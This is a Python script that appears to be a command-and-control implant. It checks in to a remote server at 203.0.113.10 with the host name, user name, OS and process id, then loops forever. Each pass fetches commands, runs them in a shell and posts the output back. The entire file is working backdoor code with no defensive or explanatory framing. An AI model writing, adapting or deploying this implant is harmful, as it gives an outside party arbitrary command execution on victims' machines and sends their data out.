import json, os, platform, socket, subprocess, time
import requests

BASE = "https://203.0.113.10:8443"
PATH = "c7f1e2a9"
POLL = 5


def send(path, obj):
    return requests.post(BASE + "/c2/" + PATH + "/" + path, json=obj, timeout=30).json()


def checkin():
    info = {"host": socket.gethostname(), "username": os.getenv("USER", ""),
            "os": platform.system().lower(), "pid": os.getpid()}
    return send("register", info)


def run(cmd):
    p = subprocess.run(cmd, shell=True, capture_output=True, timeout=300)
    return (p.stdout + p.stderr).decode("utf-8", "replace")


checkin()
while True:
    resp = send("poll", {})
    for task in resp.get("tasks", []):
        out = run(task["command"])
        send("result", {"task_id": task["id"], "output": out, "status": "done"})
    time.sleep(POLL)
